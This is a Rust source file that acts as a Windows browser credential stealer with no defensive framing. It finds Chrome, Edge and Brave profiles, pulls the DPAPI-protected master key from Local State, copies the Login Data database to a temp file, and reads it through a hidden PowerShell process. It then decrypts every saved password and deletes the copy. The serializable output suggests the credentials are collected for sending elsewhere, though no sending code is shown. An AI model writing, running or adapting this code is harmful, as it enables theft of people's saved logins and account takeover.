use serde::Serialize;

#[derive(Serialize, Clone)]
pub struct BrowserCred {
    pub browser: String,
    pub url: String,
    pub user: String,
    pub pass: String,
}

pub fn dump_all_credentials() -> Vec<BrowserCred> {
    let mut all = Vec::new();
    let local = std::env::var("LOCALAPPDATA").unwrap_or_default();

    let browsers: &[(&str, &str)] = &[
        ("Chrome", "Google\\Chrome\\User Data"),
        ("Edge", "Microsoft\\Edge\\User Data"),
        ("Brave", "BraveSoftware\\Brave-Browser\\User Data"),
    ];

    for (name, rel) in browsers {
        let base = format!("{}\\{}", local, rel);
        if std::path::Path::new(&base).exists() {
            if let Ok(mut c) = dump_chromium(name, &base) {
                all.append(&mut c);
            }
        }
    }
    all
}

fn dump_chromium(
    browser: &str,
    user_data: &str,
) -> Result<Vec<BrowserCred>, Box<dyn std::error::Error>> {
    let mut creds = Vec::new();

    let ls = format!("{}\\Local State", user_data);
    let master_key = get_master_key(&ls)?;

    let db_src = format!("{}\\Default\\Login Data", user_data);
    let db_tmp = format!(
        "{}\\~{}_logins.db",
        std::env::var("TEMP").unwrap_or_default(),
        browser
    );
    std::fs::copy(&db_src, &db_tmp)?;

    let script = format!(
        r#"
try {{
    Add-Type -AssemblyName System.Data.SQLite -ErrorAction Stop
    $c = New-Object System.Data.SQLite.SQLiteConnection("Data Source={}")
    $c.Open()
    $q = $c.CreateCommand()
    $q.CommandText = "SELECT origin_url, username_value, hex(password_value) FROM logins"
    $r = $q.ExecuteReader()
    while($r.Read()) {{ Write-Output "$($r[0])|$($r[1])|$($r[2])" }}
    $c.Close()
}} catch {{ Write-Output "DBERROR" }}
"#,
        db_tmp.replace('\'', "''")
    );

    if let Some(output) = crate::utils::win32::run_hidden(
        "powershell",
        &["-NoProfile", "-Command", &script],
    ) {
        for line in output.lines() {
            if line == "DBERROR" {
                continue;
            }
            let parts: Vec<&str> = line.splitn(3, '|').collect();
            if parts.len() == 3 {
                let url = parts[0].to_string();
                let user = parts[1].to_string();
                let enc = hex_decode(parts[2]);
                let pass = decrypt_password(&enc, &master_key);
                creds.push(BrowserCred {
                    browser: browser.into(),
                    url,
                    user,
                    pass,
                });
            }
        }
    }

    let _ = std::fs::remove_file(&db_tmp);
    Ok(creds)
}

fn get_master_key(
    local_state: &str,
) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let content = std::fs::read_to_string(local_state)?;
    let json: serde_json::Value = serde_json::from_str(&content)?;
    let key_b64 = json["os_crypt"]["encrypted_key"]
        .as_str()
        .ok_or("no key")?;
    use base64::Engine;
    let raw = base64::engine::general_purpose::STANDARD.decode(key_b64)?;
    let dpapi_blob = &raw[5..]; // Remove "DPAPI" prefix
    dpapi_decrypt(dpapi_blob)
}

fn decrypt_password(enc: &[u8], master_key: &[u8]) -> String {
    if enc.len() > 15 && (enc.starts_with(b"v10") || enc.starts_with(b"v11")) {
        let nonce = &enc[3..15];
        let ct = &enc[15..];
        use aes_gcm::aead::{Aead, KeyInit};
        use aes_gcm::{Aes256Gcm, Key, Nonce};
        let key = Key::<Aes256Gcm>::from_slice(master_key);
        let cipher = Aes256Gcm::new(key);
        cipher
            .decrypt(Nonce::from_slice(nonce), ct)
            .ok()
            .and_then(|p| String::from_utf8(p).ok())
            .unwrap_or_default()
    } else {
        dpapi_decrypt(enc)
            .map(|b| String::from_utf8_lossy(&b).to_string())
            .unwrap_or_default()
    }
}

fn dpapi_decrypt(data: &[u8]) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    // Declare DPAPI structs and function manually to avoid type mismatches
    #[repr(C)]
    struct CryptBlob {
        cb_data: u32,
        pb_data: *mut u8,
    }

    #[link(name = "crypt32")]
    extern "system" {
        fn CryptUnprotectData(
            pDataIn: *const CryptBlob,
            ppszDataDescr: *mut *mut u16,
            pOptionalEntropy: *const CryptBlob,
            pvReserved: *const std::ffi::c_void,
            pPromptStruct: *const std::ffi::c_void,
            dwFlags: u32,
            pDataOut: *mut CryptBlob,
        ) -> i32;
    }

    #[link(name = "kernel32")]
    extern "system" {
        fn LocalFree(hMem: *mut std::ffi::c_void) -> *mut std::ffi::c_void;
    }

    unsafe {
        let input = CryptBlob {
            cb_data: data.len() as u32,
            pb_data: data.as_ptr() as *mut u8,
        };
        let mut output = CryptBlob {
            cb_data: 0,
            pb_data: std::ptr::null_mut(),
        };

        if CryptUnprotectData(
            &input,
            std::ptr::null_mut(),
            std::ptr::null(),
            std::ptr::null(),
            std::ptr::null(),
            0,
            &mut output,
        ) == 0
        {
            return Err("DPAPI failed".into());
        }

        let result =
            std::slice::from_raw_parts(output.pb_data, output.cb_data as usize).to_vec();

        LocalFree(output.pb_data as *mut std::ffi::c_void);

        Ok(result)
    }
}

fn hex_decode(hex: &str) -> Vec<u8> {
    let hex = hex.trim();
    (0..hex.len())
        .step_by(2)
        .filter_map(|i| hex.get(i..i + 2).and_then(|s| u8::from_str_radix(s, 16).ok()))
        .collect()
}
